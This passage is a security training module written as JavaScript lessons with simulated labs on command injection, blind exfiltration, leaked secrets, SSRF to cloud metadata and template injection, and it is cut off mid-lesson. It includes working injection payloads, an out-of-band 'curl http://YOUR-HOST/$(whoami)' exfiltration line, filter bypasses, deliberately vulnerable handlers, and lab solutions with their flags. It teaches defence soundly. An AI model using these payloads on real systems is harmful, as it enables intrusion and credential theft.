/* Module 4: From a web bug to a shell on the box, for the engineers who write
   the code these bugs live in. Every lab is SIMULATED in the browser: the
   "servers" below are plain handler functions, and the commands they appear to
   run execute against an in-memory Machine via Shell.runOn, so an injected
   `; cat /etc/passwd` really runs there, as www-data, and nothing touches your
   real computer. Flags are plain text in this file; solve them in the lab. */

import { Shell } from '../../lib/shell.js'
import { escapeHtml, httpRequest } from '../../lib/net.js'
import { normPath } from '../../lib/machine.js'

/* A tiny HTML wrapper so the lab pages look like a real app. */
const page = (title, body) =>
  `<!doctype html><html><head><title>${title}</title></head><body>` +
  `<h2 style="margin-top:0">${title}</h2>${body}</body></html>`

export const m04 = {
  id: 'm04-backend',
  num: 4,
  status: 'ready',
  level: 'Intermediate',
  title: 'From Web Bug to Shell: Injection and RCE',
  summary:
    'How a single backend bug becomes remote code execution, and what an attacker does next, for engineers who write the code these bugs live in.',
  intro: `Module 3 got you a [[foothold|foothold]] through the browser. This module is about the most valuable foothold of all: making the **server itself** run commands you choose. That is [[rce|Remote Code Execution]] (RCE), and it almost always starts with the same mistake: untrusted input reaching something that treats it as code: a shell, an [[http|HTTP]] client, a [[template-engine|template engine]], a config file.

You write these systems, so you have an edge. You know that \`exec()\` spawns \`/bin/sh\`, that an HTTP client will happily fetch \`http://169.254.169.254\`, that a template string is just source code with holes in it. We will turn each of those into a flag, then write the fixed version in Node and Python.

Every lab runs against a **simulated** server and a **simulated** Linux box in your browser. The injected commands really execute, against the in-memory machine, as the web server's user. Nothing reaches the real internet or your real computer.`,

  lessons: [
    /* ───────────────────────── 1. OS command injection ───────────────────── */
    {
      id: 'cmd-injection',
      title: 'OS command injection',
      summary: 'When user input lands in a shell command line, you own the shell.',
      minutes: 25,
      body: `
## The bug in one sentence

**[[command-injection|Command injection]]** happens when a program builds a shell command line out of untrusted input and hands it to a shell. The shell does what shells do (it interprets [[metacharacters|metacharacters]]), and your "argument" becomes extra commands.

The classic shape, in Node:

\`\`\`js
const { exec } = require('child_process')
app.get('/ping', (req, res) => {
  // host comes straight from the query string
  exec(\`ping -c 1 \${req.query.host}\`, (err, stdout) => res.send(stdout))
})
\`\`\`

The developer pictured \`ping -c 1 example.com\`. But \`exec\` runs its string through \`/bin/sh -c\`. So if \`host\` is \`example.com; id\`, the shell sees **two** commands:

\`\`\`
ping -c 1 example.com ; id
\`\`\`

and runs both, as whatever user the web server runs as (often [[www-data|\`www-data\`]]).

## The metacharacters that matter

A shell treats these as control, not data. Any one of them ends your "argument" and starts something new:

| Syntax | Meaning | Example injection |
|---|---|---|
| \`;\` | run the next command | \`x; id\` |
| \`|\` | pipe output into the next command | \`x | id\` |
| \`&&\` | run next **if the first succeeds** | \`x && id\` |
| \`||\` | run next **if the first fails** | \`nonexistent || id\` |
| \`$(cmd)\` | [[command-substitution\\|command substitution]]: run \`cmd\`, paste its output | \`x$(id)\` |
| \`\\\`cmd\\\`\` | older command substitution (backticks) | \`x\\\`id\\\`\` |
| \`&\` | run in the background | \`x & id\` |
| newline | a line break is a command separator too | |

An attacker's job is simply to find input that reaches a shell and slip one of these in.

## Finding it

You probe anything that looks like it runs a tool: a "ping/traceroute" box, a "convert image" upload, a "generate PDF", a "git clone this repo". Send a harmless separator and watch for a change in timing, output or errors:

\`\`\`
127.0.0.1; id
127.0.0.1 && whoami
127.0.0.1$(sleep 5)         # did the response take 5s longer?
\`\`\`

Once you have execution, you orient yourself exactly like Module 1: \`id\`, \`ls\`, \`cat\` the interesting files, look for credentials.

## Why \`exec\` is the trap, and how to fix it

The root cause is **invoking a shell at all**. If there is no shell, there are no metacharacters to abuse.

**Vulnerable (Node):**
\`\`\`js
const { exec } = require('child_process')
exec(\`ping -c 1 \${host}\`)            // host flows into /bin/sh -c
\`\`\`

**Fixed (Node)**: pass the program and an **array of arguments**; no shell is involved, so \`; id\` is just a (nonsensical) hostname:
\`\`\`js
const { execFile } = require('child_process')
execFile('ping', ['-c', '1', host], (err, stdout) => { /* ... */ })
\`\`\`

**Vulnerable (Python):**
\`\`\`python
import os
os.system(f"ping -c 1 {host}")        # shell = True in disguise
subprocess.run(f"ping -c 1 {host}", shell=True)
\`\`\`

**Fixed (Python)**: argument list, \`shell=False\` (the default):
\`\`\`python
import subprocess
subprocess.run(["ping", "-c", "1", host], shell=False, timeout=5)
\`\`\`

On top of "no shell", **validate the input** for what it is supposed to be. A hostname or IP matches a tight [[allowlist|allowlist]]; reject everything else:

\`\`\`js
if (!/^[a-zA-Z0-9.-]{1,253}$/.test(host)) return res.status(400).send('bad host')
\`\`\`

[[defense-in-depth|Defence in depth]]: run the service as an unprivileged user, drop it in a [[container|container]] with a read-only filesystem, and never let it reach the secrets it does not need. You cannot always prevent the bug, but you can make the shell it gives up worthless.

> **Rule of thumb:** if you are building a command as a *string*, you are one metacharacter away from [[rce|RCE]]. Build it as an *[[argv|argument vector]]* instead.
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the network diagnostics page',
        brief: `**NetOps** gives staff a little web tool to ping a host. It runs \`ping -c 1 <your input>\` on the server as the \`www-data\` user. Confirm it is injectable, then read the flag the ops team left in the web root at \`/var/www/flag.txt\`.`,
        flag: 'FLAG{shell_metacharacters_bite}',
        hints: [
          'A normal value like `10.10.0.5` returns three ping replies. What happens if you add `; id` after it?',
          'The command runs as `www-data`. Chain a second command with `;`, `&&` or `|`.',
          'Put `10.10.0.5; cat /var/www/flag.txt` in the box. The flag prints under the ping output.',
        ],
        solution: `
The input is concatenated straight into \`ping -c 1 <input>\` and run by a shell.

1. Prove execution. Enter:
\`\`\`
10.10.0.5; id
\`\`\`
You get the ping replies **and** \`uid=1000(www-data) ...\`. Two commands ran.

2. Read the flag:
\`\`\`
10.10.0.5; cat /var/www/flag.txt
\`\`\`
\`FLAG{shell_metacharacters_bite}\` prints below the ping output. \`| cat /var/www/flag.txt\` and \`&& cat /var/www/flag.txt\` work just as well.

**Fix:** \`execFile('ping', ['-c','1', host])\` (no shell) plus a hostname allowlist.`,
        scenario: {
          startUrl: 'http://10.10.0.5/',
          hosts: {
            '10.10.0.5': {
              names: ['netdiag.lab'],
              ports: {
                80: {
                  service: 'http',
                  version: 'nginx/1.24.0',
                  http: async (req, net) => {
                    const host = req.query.host || req.form.host || ''
                    const form = `<form method="GET" action="/">
                      <label>Host to ping: <input name="host" value="${escapeHtml(host)}" size="40" autofocus></label>
                      <button>Run</button></form>`
                    if (!host) return page('NetOps · Network Diagnostics', form + '<p>Enter a host or IP address and we will ping it from the server.</p>')
                    const m = net.machineFor('10.10.0.5')
                    const out = await Shell.runOn(m, net, 'www-data', `ping -c 1 ${host}`)
                    return page('NetOps · Network Diagnostics', form + `<h3>Result</h3><pre>${escapeHtml(out)}</pre>`)
                  },
                },
              },
              machine: {
                host: 'web01',
                users: { 'www-data': {} },
                fs: {
                  '/var/www/flag.txt': { c: 'FLAG{shell_metacharacters_bite}\n', o: 'www-data', m: '644' },
                  '/var/www/html/index.html': { c: '<h1>NetOps</h1>\n', o: 'www-data' },
                  '/etc/passwd': 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:1000:1000:www-data:/var/www:/usr/sbin/nologin\n',
                },
              },
            },
          },
        },
        test: {
          http: [{ method: 'GET', url: 'http://10.10.0.5/?host=10.10.0.5%3B%20cat%20/var/www/flag.txt' }],
        },
      },
    },

    /* ───────────────────── 2. Blind injection + filter bypass ────────────── */
    {
      id: 'blind-injection',
      title: 'Blind injection and filter bypass',
      summary: 'No output on the page, and a filter in the way. Get the data out anyway.',
      minutes: 30,
      body: `
## When you cannot see the output

Real targets rarely echo the command output back. The endpoint queues a job, sends an email, writes a log, and tells you nothing. This is **[[blind-injection|blind]]** [[command-injection|command injection]]. You still have execution; you just need another channel to learn the result.

Three standard channels:

1. **[[time-based|Time-based]]**: make the server pause and measure the response. \`x; sleep 5\` taking 5 seconds longer confirms execution without any output. You can even [[exfiltration|exfiltrate]] one bit at a time: \`$(test <condition> && sleep 5)\`.
2. **[[oob|Out-of-band]] (OOB)**: make the server reach *you*: \`x; curl http://YOUR-HOST/$(whoami)\` or a [[dns|DNS]] lookup of \`$(whoami).yourdomain\`. The request arriving at your server carries the data. This is how you confirm injection on a box that returns nothing (e.g. the classic [[log4shell|Log4Shell]] probe).
3. **[[second-order|Second-order]] / write-to-web-root**: if the box runs a web server, write the command output into a file the web server serves, then fetch it over [[http|HTTP]]. That is this lab.

## Filters, and why they lose

Teams often "fix" injection by blocking characters instead of removing the shell. That is a [[denylist|denylist]], and denylists leak. If they block \`;\` you still have \`|\`, \`&&\`, \`||\`, newlines and \`$()\`. If they block **spaces**, the shell offers several ways to make whitespace without typing a space:

| Technique | Looks like | Note |
|---|---|---|
| [[ifs\\|\`$IFS\`]] / \`\${IFS}\` | \`cat\${IFS}/etc/passwd\` | the Internal Field Separator expands to whitespace on a real shell |
| Tab instead of space | [[url-encoding\\|URL-encode]] a real tab as \`%09\` | the shell splits on tabs too |
| [[brace-expansion\\|Brace expansion]] | \`{cat,/etc/passwd}\` | the comma becomes an argument boundary |
| [[redirection\\|Redirection]] | \`cat</etc/passwd\` | \`<\` needs no space around it |

**In this lab's shell, use redirection.** \`<\` feeds a file to a command's standard input and \`>\` sends output to a file, and neither needs a surrounding space. That lets you build a whole command with no space characters at all.

## The plan for this lab

The page blocks \`;\`, \`&\` and whitespace, and shows you nothing. But the server also serves static files from its [[web-root|web root]], \`/var/www/html\`. So:

1. Use \`|\` to chain a second command (no \`;\` needed).
2. Read the flag file and redirect it into the web root, with no spaces:
   \`cat</var/www/flag.txt>/var/www/html/out.txt\`
3. Fetch \`http://host/out.txt\` in the browser. There is your output.

## Defending blind injection

The fix is identical to lesson 1 (**do not call a shell, validate the input**) because blind and visible injection are the *same bug* seen through different windows. A denylist of characters is not a fix; it is a speed bump. Two extra habits help you catch what you miss:

- **[[egress-filtering|Egress filtering]].** A diagnostics box has no business making outbound DNS or HTTP to the internet. Block it, and OOB exfiltration dies.
- **Logging and alerting on the tool's own behaviour.** A \`ping\` helper that suddenly spawns [[curl|\`curl\`]], \`cat\` or \`/bin/sh\` is an incident. [[seccomp|Seccomp]]/AppArmor profiles can forbid those \`execve\`s outright.

**Fixed (Node), same as before. The shape never changes:**
\`\`\`js
const { execFile } = require('child_process')
if (!/^[a-zA-Z0-9.-]{1,253}$/.test(host)) return res.status(400).end()
execFile('ping', ['-c', '1', host], { timeout: 5000 }, done)
\`\`\`
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the silent report queue',
        brief: `This diagnostics endpoint (\`/diag\`) runs \`ping -c 1 <input>\` as \`www-data\` but only ever replies **"Report queued."** You never see the output. Worse, it rejects \`;\`, \`&\` and any whitespace. The flag is in \`/var/www/flag.txt\` (which the static server will **not** serve directly). The box serves static files from \`/var/www/html\`. Get the flag out.`,
        flag: 'FLAG{blind_but_not_silent}',
        hints: [
          'You cannot read the response, so make the injected command leave its result somewhere you *can* read: the web root `/var/www/html`.',
          'The filter blocks `;` and spaces. Use `|` instead of `;`, and build a payload with no spaces: `<` and `>` need no space around them.',
          'Send `host=x|cat</var/www/flag.txt>/var/www/html/out.txt` to `/diag`, then browse to `/out.txt`.',
        ],
        solution: `
Output is blind and the filter blocks \`;\` and whitespace, so we chain with \`|\` and avoid spaces with redirection.

1. Trigger the write (in the address bar or the diagnostics form). The raw payload is:
\`\`\`
x|cat</var/www/flag.txt>/var/www/html/out.txt
\`\`\`
   As a URL: \`http://10.10.0.6/diag?host=x%7Ccat%3C/var/www/flag.txt%3E/var/www/html/out.txt\`.
   The page still says "Report queued." That is fine, the command ran.
2. Read your file back over HTTP:
\`\`\`
http://10.10.0.6/out.txt
\`\`\`
   \`FLAG{blind_but_not_silent}\` is served straight back to you.

Why it works: \`ping -c 1 x\` fails, \`|\` starts a new command, \`cat</var/www/flag.txt\` reads the flag with no space, and \`>/var/www/html/out.txt\` drops it into the web root. The static file server does the exfiltration for you.

**Fix:** no shell (\`execFile\`), allowlist the host, and note that the character denylist never actually stopped the attack.`,
        scenario: {
          startUrl: 'http://10.10.0.6/',
          hosts: {
            '10.10.0.6': {
              names: ['diag.lab'],
              ports: {
                80: {
                  service: 'http',
                  version: 'Apache/2.4.58',
                  http: async (req, net) => {
                    const m = net.machineFor('10.10.0.6')
                    // Static file server for the web root, but no directory traversal.
                    if (req.path !== '/' && req.path !== '/diag') {
                      if (req.path.includes('..')) return { status: 400, body: 'Bad Request' }
                      try {
                        const body = m.read('www-data', normPath('/var/www/html' + req.path))
                        return { body, headers: { 'content-type': 'text/plain' } }
                      } catch { return { status: 404, body: '404 Not Found' } }
                    }
                    if (req.path === '/diag') {
                      const host = req.query.host || req.form.host || ''
                      if (!host) return { status: 400, body: 'missing host' }
                      if (/[;&\s]/.test(host)) return page('Diagnostics', '<p>Blocked: host contains illegal characters (no spaces, ";" or "&").</p>')
                      // the output is deliberately thrown away; this is blind
                      await Shell.runOn(m, net, 'www-data', `ping -c 1 ${host}`)
                      return page('Diagnostics', '<p>Report queued. An operator will review the results.</p>')
                    }
                    const form = `<form method="GET" action="/diag">
                      <label>Host: <input name="host" size="40" autofocus></label><button>Queue report</button></form>`
                    return page('Diagnostics Queue', form + '<p>Submitted hosts are checked by a background worker. Results are not shown here.</p>')
                  },
                },
              },
              machine: {
                host: 'web02',
                users: { 'www-data': {} },
                env: { IFS: ' ' },
                fs: {
                  '/var/www/flag.txt': { c: 'FLAG{blind_but_not_silent}\n', o: 'www-data', m: '600' },
                  '/var/www/html': { d: true, o: 'www-data', m: '755' },
                  '/var/www/html/index.html': { c: '<h1>diag</h1>\n', o: 'www-data' },
                },
              },
            },
          },
        },
        test: {
          http: [
            { method: 'GET', url: 'http://10.10.0.6/diag?host=x%7Ccat%3C/var/www/flag.txt%3E/var/www/html/out.txt' },
            { method: 'GET', url: 'http://10.10.0.6/out.txt' },
          ],
        },
      },
    },

    /* ───────────────────────── 3. Secrets exposure ───────────────────────── */
    {
      id: 'secrets-exposure',
      title: 'Leaked secrets: .env, .git and debug endpoints',
      summary: 'Half of real breaches skip the exploit. The key was lying in the web root.',
      minutes: 25,
      body: `
## The exploit is often just a URL

Before you reach for a clever injection, check whether the keys to the kingdom are simply being served. They frequently are. Deployments leak secrets in boringly predictable places:

| What leaks | Where to look | Why it is there |
|---|---|---|
| App config & DB/API creds | [[dotenv\\|\`/.env\`]], \`/config.php.bak\`, \`/application.yml\` | copied into the [[web-root\\|web root]], served as a static file |
| Source + history | \`/.git/\` (try \`/.git/config\`, \`/.git/HEAD\`) | \`git clone\`/\`git pull\` on the server left the repo under the docroot |
| Secrets & internals | \`/actuator/env\`, \`/debug\`, \`/phpinfo.php\` | debug features left on in production |
| Everything | a verbose **[[stack-trace\\|stack trace]]** on an error | framework in debug mode prints config, paths, sometimes secrets |

An \`.env\` served over [[http|HTTP]] is a 20-second game over: it usually holds the database password, a [[jwt|JWT]] [[signing-secret|signing secret]], cloud keys and third-party API tokens.

## Turning a leaked token into access

A secret is only interesting when you *use* it. The pattern:

1. **Discover** the leak (\`GET /.env\`).
2. **Read** a credential: a DB password, an [[api-key|API key]], an admin token.
3. **Replay** it where it grants power: the database, the cloud API, or an internal admin endpoint that trusts a [[bearer-token|\`Authorization: Bearer <token>\`]] header.

That is the whole chain in this lab: the \`.env\` leaks \`ADMIN_API_TOKEN\`, and the admin API hands over the flag to anyone who presents it.

## Why this keeps happening, and how to stop it

**Do not ship the secret.**
- Keep \`.env\`, \`.git\`, backups and dumps **out of the document root**. Your web server should 404 them. For nginx: \`location ~ /\\. { deny all; }\`.
- Inject secrets at runtime from a [[secret-manager|secret manager]] (Vault, AWS/GCP Secrets Manager, k8s secrets) or [[environment-variable|environment variables]] set by the orchestrator, not a file that can be copied by accident.
- Build artifacts should be minimal: a [[multi-stage-build|multi-stage Docker build]] that copies only the compiled app, never the repo and its \`.git\`.

**Turn debug off in production.** \`APP_DEBUG=false\`, \`FLASK_DEBUG=0\`, \`NODE_ENV=production\`. Lock down Spring Boot [[actuator|Actuator]] (\`management.endpoints.web.exposure.include\` should not be \`*\`). Return a generic 500 page; log the stack trace server-side only.

**Scan for leaks continuously.** [[pre-commit-hook|Pre-commit hooks]] and CI [[secret-scanning|secret scanners]] (gitleaks, trufflehog, GitHub secret scanning) catch keys *before* they ship. And when a secret does leak, the only safe response is to **rotate it**. Assume it is burned.

**[[least-privilege|Least privilege]] for every credential.** The token in this lab can read everything. A token scoped to exactly one read-only operation would have leaked far less. Short [[ttl|TTLs]] and per-service identities limit the [[blast-radius|blast radius]] when (not if) one gets out.

\`\`\`js
// Vulnerable: debug handler that dumps the environment in production
app.get('/debug', (req, res) => res.json(process.env))   // leaks every secret

// Better: never expose it, and gate any diagnostics behind auth + non-prod
if (process.env.NODE_ENV !== 'production') app.get('/debug', requireAdmin, handler)
\`\`\`
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the exposed .env',
        brief: `**ShopFast** runs an admin API at \`/admin/secret\` that requires an \`Authorization: Bearer <token>\` header. You do not have the token, but the deploy was sloppy. Find the leak, read the admin token, and call the admin API to get the flag. The **Request builder** tab lets you add headers.`,
        flag: 'FLAG{dot_env_in_the_webroot}',
        hints: [
          'Before attacking the admin API, look for files that should never be served: `/.env`, `/.git/config`, `/actuator/env`.',
          '`GET /.env` returns the app config, including `ADMIN_API_TOKEN=...`.',
          'In the Request builder, send `GET /admin/secret` with a header line `Authorization: Bearer <that token>`.',
        ],
        solution: `
1. Grab the leaked config:
\`\`\`
GET /.env
\`\`\`
   It contains \`ADMIN_API_TOKEN=adm_live_3b9c2f7a1e8d4\` (also reachable via \`/actuator/env\`).
2. Replay the token against the admin API. In the Request builder:
\`\`\`
GET http://10.10.0.7/admin/secret
Authorization: Bearer adm_live_3b9c2f7a1e8d4
\`\`\`
   The API returns \`{ "flag": "FLAG{dot_env_in_the_webroot}" }\`.

**Fix:** keep \`.env\`/\`.git\` out of the web root (\`location ~ /\\. { deny all; }\`), load secrets from a secret manager, disable actuator/debug in prod, and scope + rotate the token.`,
        scenario: {
          startUrl: 'http://10.10.0.7/',
          hosts: {
            '10.10.0.7': {
              names: ['shopfast.lab'],
              ports: {
                80: {
                  service: 'http',
                  version: 'nginx/1.24.0',
                  http: async (req) => {
                    const TOKEN = 'adm_live_3b9c2f7a1e8d4'
                    const env = [
                      'APP_ENV=production',
                      'APP_DEBUG=false',
                      'DB_HOST=10.10.0.30',
                      'DB_USER=shopfast',
                      'DB_PASSWORD=sunflower-mocha-42',
                      `ADMIN_API_TOKEN=${TOKEN}`,
                      'STRIPE_KEY=sk_live_not_a_real_key',
                    ].join('\n') + '\n'
                    if (req.path === '/.env') return { body: env, headers: { 'content-type': 'text/plain' } }
                    if (req.path === '/actuator/env') {
                      return { body: { propertySources: [{ name: 'systemEnvironment', properties: { ADMIN_API_TOKEN: { value: TOKEN } } }] } }
                    }
                    if (req.path === '/.git/config') {
                      return { body: '[core]\n\trepositoryformatversion = 0\n[remote "origin"]\n\turl = https://ci-bot:ghp_leakedCItoken@github.com/shopfast/store.git\n', headers: { 'content-type': 'text/plain' } }
                    }
                    if (req.path === '/admin/secret') {
                      const auth = req.headers.authorization || ''
                      if (auth === `Bearer ${TOKEN}`) return { body: { ok: true, flag: 'FLAG{dot_env_in_the_webroot}' } }
                      return { status: 401, body: { error: 'missing or invalid bearer token' } }
                    }
                    return page('ShopFast', '<p>Welcome to ShopFast. Our admin API lives at <code>/admin/secret</code> and requires a bearer token.</p><!-- TODO(ops): stop deploying the whole repo, .env keeps ending up in the docroot -->')
                  },
                },
              },
            },
          },
        },
        test: {
          http: [
            { method: 'GET', url: 'http://10.10.0.7/.env' },
            { method: 'GET', url: 'http://10.10.0.7/admin/secret', headers: { Authorization: 'Bearer adm_live_3b9c2f7a1e8d4' } },
          ],
        },
      },
    },

    /* ───────────────────────────── 4. SSRF ───────────────────────────────── */
    {
      id: 'ssrf',
      title: 'Server-Side Request Forgery (SSRF)',
      summary: 'Make the server fetch a URL of your choosing, and reach what you cannot.',
      minutes: 30,
      body: `
## The server is a browser you control

Lots of features fetch a URL on the server's behalf: "import from URL", "add a link preview", [[webhook|webhooks]], PDF/screenshot generators, avatar-by-URL. If the server fetches a URL **you supply**, you have **[[ssrf|SSRF]]**: you can point it at things *the server* can reach but *you* cannot.

\`\`\`js
app.post('/preview', async (req, res) => {
  const r = await fetch(req.body.url)      // url is attacker-controlled
  res.send(await r.text())
})
\`\`\`

From the public internet you can only talk to the front door. The server, however, sits inside the network and can reach:

- **Internal services**: admin panels, databases, dashboards bound to private IPs or \`localhost\`, built with "no one outside can reach this" as their only defence.
- **The [[metadata-service|cloud metadata service]]** at \`http://169.254.169.254/\`. On a cloud VM this returns instance config and, crucially, **temporary [[iam|IAM credentials]]** for the role attached to the machine. SSRF to metadata is how several very large breaches started.

## Reaching the metadata service

On AWS [[imds|IMDSv1]] the credentials are a plain GET away:

\`\`\`
http://169.254.169.254/latest/meta-data/iam/security-credentials/
→ s3-backup-role
http://169.254.169.254/latest/meta-data/iam/security-credentials/s3-backup-role
→ { "AccessKeyId": "...", "SecretAccessKey": "...", "Token": "..." }
\`\`\`

Those keys let you act as the server's role against the cloud API.

## Beating a naive blocklist

The common "fix" is to [[denylist|blocklist]] the scary strings: \`169.254.169.254\` and \`localhost\`. Blocklists of hostnames are easy to walk around, because **many names point at the same place**:

- \`localhost\` is blocked, but \`127.0.0.1\`, \`127.1\`, \`0.0.0.0\`, \`[::1]\`, or \`2130706433\` (decimal) are not.
- The metadata IP is blocked, but a [[dns|DNS]] name that resolves to it is not. Cloaking services and plain internal DNS entries (\`metadata.internal\`) sail straight through.
- Decimal/octal/hex IP encodings, redirects (the blocklist checks your URL, then the server follows a 302 to \`169.254.169.254\`), and IPv6 forms all bypass string matching.

In this lab the blocklist rejects the literal \`169.254.169.254\` and \`localhost\`. You will reach the metadata service through its DNS name \`metadata.internal\`, and the [[loopback|localhost]]-only admin service through \`127.0.0.1\`.

## The subtle fix: allowlist and resolve-then-check

You cannot denylist your way out of SSRF. What works:

1. **[[allowlist|Allowlist]]** the destinations the feature legitimately needs (specific hosts/domains, https only). Reject everything else. If it only ever fetches \`https://*.trusted-cdn.com\`, enforce exactly that.
2. **Resolve the hostname yourself, then validate the resulting IP** against a denylist of private ranges ([[rfc1918|RFC 1918]], loopback, [[link-local|link-local]] \`169.254.0.0/16\`), and **connect to that same IP**. Beware **[[dns-rebinding|DNS rebinding]]**: if you resolve for the check and then let the [[http|HTTP]] client resolve again, an attacker's DNS can return a public IP the first time and \`169.254.169.254\` the second. Pin the checked IP.
3. **Disable redirects**, or re-run the IP check on every hop.
4. **Require IMDSv2.** It needs a \`PUT\` to fetch a [[session|session token]] first and sets a hop limit, so a simple GET-based SSRF cannot read credentials. Set \`HttpTokens=required\` on your instances.
5. **Network [[egress-filtering|egress policy]].** The app server should not be able to open arbitrary outbound connections at all.

**Fixed (Node), allowlist + pinned IP (sketch):**
\`\`\`js
const { lookup } = require('dns/promises')
const net = require('net')
const ALLOW = new Set(['images.trusted-cdn.com'])
async function safeFetch(raw) {
  const u = new URL(raw)
  if (u.protocol !== 'https:' || !ALLOW.has(u.hostname)) throw new Error('blocked')
  const { address } = await lookup(u.hostname)          // resolve once
  if (isPrivate(address)) throw new Error('blocked')      // 127/8, 10/8, 169.254/16, ...
  return fetch(\`https://\${address}\`, { headers: { host: u.hostname }, redirect: 'error' })
}
\`\`\`
`,
      challenge: {
        type: 'browser',
        title: 'Lab: the link-preview fetcher',
        brief: `**Snapshots** generates a preview of any URL you paste; the server fetches it for you (\`/preview?url=...\`). It refuses URLs containing \`169.254.169.254\` or \`localhost\`. This box is a cloud VM: its metadata service answers on \`169.254.169.254\` (DNS name \`metadata.internal\`) and exposes IAM credentials. Steal the credentials. The secret key is the flag.`,
        flag: 'FLAG{ssrf_to_the_metadata_service}',
        hints: [
          'You cannot reach `169.254.169.254` directly, and the literal string is blocked. Is there another *name* that points at the same address?',
          'Try fetching `http://metadata.internal/latest/meta-data/iam/security-credentials/` to list the role, then request that role.',
          'Set `url=http://metadata.internal/latest/meta-data/iam/security-credentials/s3-backup-role`. The JSON `SecretAccessKey` is the flag. (The internal admin panel at `http://127.0.0.1:8080/` is a second way in.)',
        ],
        solution: `
The blocklist only matches the literal strings \`169.254.169.254\` and \`localhost\`, so use names that dodge it.

1. List the instance role through the metadata DNS name:
\`\`\`
/preview?url=http://metadata.internal/latest/meta-data/iam/security-credentials/
→ s3-backup-role
\`\`\`
2. Fetch that role's credentials:
\`\`\`
/preview?url=http://metadata.internal/latest/meta-data/iam/security-credentials/s3-backup-role
\`\`\`
   The response includes \`"SecretAccessKey": "FLAG{ssrf_to_the_metadata_service}"\`.

**Alternative:** \`url=http://127.0.0.1:8080/\` reaches the localhost-only admin panel (\`localhost\` is blocked, \`127.0.0.1\` is not) which prints the same flag.

**Fix:** allowlist destinations, resolve-then-pin the IP and reject \`169.254.0.0/16\`/loopback, disable redirects, and require IMDSv2.`,
        scenario: {
          startUrl: 'http://10.10.0.8/',
          hosts: {
            '10.10.0.8': {
              names: ['snapshots.lab'],
              ports: {
                80: {
                  service: 'http',
                  version: 'gunicorn/21.2',
                  http: async (req, net) => {
                    if (req.path === '/preview') {
                      const url = req.query.url || ''
                      const form = `<form method="GET" action="/preview">
                        <label>URL: <input name="url" size="60" value="${escapeHtml(url)}" autofocus></label><button>Preview</button></form>`
                      if (!url) return page('Snapshots', form)
                      if (/169\.254\.169\.254|localhost/i.test(url)) {
                        return page('Snapshots', form + '<p>Refused: that host is not allowed.</p>')
                      }
                      try {
                        const r = await httpRequest(net, { url, from: '10.10.0.8' })
                        return page('Snapshots', form + `<h3>Preview of ${escapeHtml(url)}</h3><pre>${escapeHtml(r.body)}</pre>`)
                      } catch (e) {
                        return page('Snapshots', form + `<p>Could not fetch: ${escapeHtml(e.message)}</p>`)
                      }
                    }
                    return page('Snapshots', '<p>Paste any URL and we will render a preview. Try <code>/preview?url=https://example.com</code>.</p>')
                  },
                },
                // internal admin, bound to localhost only
                8080: {
                  service: 'http',
                  localOnly: true,
                  http: async () => ({ body: 'INTERNAL ADMIN PANEL\nstatus: ok\nflag: FLAG{ssrf_to_the_metadata_service}\n', headers: { 'content-type': 'text/plain' } }),
                },
              },
            },
            // the cloud instance metadata service: unreachable from the learner
            '169.254.169.254': {
              internal: true,
              names: ['metadata.internal'],
              ports: {
                80: {
                  service: 'http',
                  http: async (req) => {
                    const base = '/latest/meta-data/iam/security-credentials/'
                    if (req.path === base) return { body: 's3-backup-role', headers: { 'content-type': 'text/plain' } }
                    if (req.path.startsWith(base)) {
                      return {
                        body: {
                          Code: 'Success',
                          Type: 'AWS-HMAC',
                          AccessKeyId: 'ASIAXFAKEKEYEXAMPLE',
                          SecretAccessKey: 'FLAG{ssrf_to_the_metadata_service}',
                          Token: 'IQoJb3Jp…(truncated)',
                          Expiration: '2030-01-01T00:00:00Z',
                        },
                      }
                    }
                    if (req.path === '/latest/meta-data/' || req.path === '/') {
                      return { body: 'ami-id\nhostname\niam/\ninstance-id\n', headers: { 'content-type': 'text/plain' } }
                    }
                    return { status: 404, body: 'not found' }
                  },
                },
              },
            },
          },
        },
        test: {
          http: [
            { method: 'GET', url: 'http://10.10.0.8/preview?url=http://metadata.internal/latest/meta-data/iam/security-credentials/s3-backup-role' },
          ],
        },
      },
    },

    /* ───────────────────── 5. Server-side template injection ──────────────── */
    {
      id: 'ssti',
      title: 'Server-side template injection (SSTI)',
      summary: 'When user input is rendered *as* a template, the template language is your shell.',
      minutes: 25,
      body: `
## Data vs. template

A [[template-engine|template engine]] turns a template plus data into a string: \`Hello {{ name }}\` + \`{name: "Sam"}\` → \`Hello Sam\`. The holes (\`{{ ... }}\`) are tiny programs in the engine's language. That is fine, **as long as the template is written by you and only the data comes from the user.**

The bug is mixing the two: building the *template* out of user input.

\`\`\`js
// Vulnerable: the user's name becomes part of the template source
app.get('/hi', (req, res) => {
  const tpl = "Hello " + req.query.name            // attacker controls template text
  res.send(engine.render(tpl))                       // their {{...}} gets executed
})
\`\`\`

Now \`name = {{7*7}}\` renders as \`Hello 49\`. The engine evaluated the user's expression. From "evaluate an expression" it is usually a short hop to "evaluate *any* expression", including ones that reach the runtime and run OS commands.

## Detecting it

The universal probe is a math expression, because it is harmless and unambiguous:

\`\`\`
{{7*7}}        → 49    means a template engine ran it (Jinja2, Twig, Nunjucks, …)
\${7*7}         → 49    Freemarker / some JS template libs
#{7*7}         → 49    Thymeleaf-style
\`\`\`

If \`{{7*7}}\` comes back as \`49\`, you have [[ssti|SSTI]]. If it comes back literally as \`{{7*7}}\`, you do not. Which engine it is tells you how to escalate, since each has its own route from expression to [[rce|RCE]]:

| Engine | Language | Typical RCE route |
|---|---|---|
| [[jinja2\\|Jinja2]] (Python/Flask) | Python expressions | walk \`"".__class__.__mro__\` to \`subprocess\` |
| Twig (PHP) | Twig | \`{{ ['id']|filter('system') }}\` |
| Freemarker (Java) | FTL | \`<#assign ex="freemarker.template.utility.Execute"?new()>\` |
| Handlebars / Nunjucks (JS) | JS | reach \`constructor.constructor('return process')()\` |

## This lab's toy engine

To keep everything in your browser we use a deliberately tiny engine. It evaluates \`{{ ... }}\` and supports:

- integer arithmetic: \`{{7*7}}\` → \`49\` (your detection probe), and
- one **accidentally exposed helper**: \`{{ system('cmd') }}\`, which runs a shell command on the server.

That exposed-helper gap stands in for the real-world escalation: in Jinja2/Twig/Freemarker you don't *get* a \`system()\` function, you *build* a path to one through the object graph. The lesson is identical: once the engine evaluates your expression, reaching the OS is a matter of time.

## The only real fix

**Never render user input as a template.** Keep the template static and pass user values as **data**:

\`\`\`js
// Fixed: template is a constant; the name is data, auto-escaped, never parsed as template
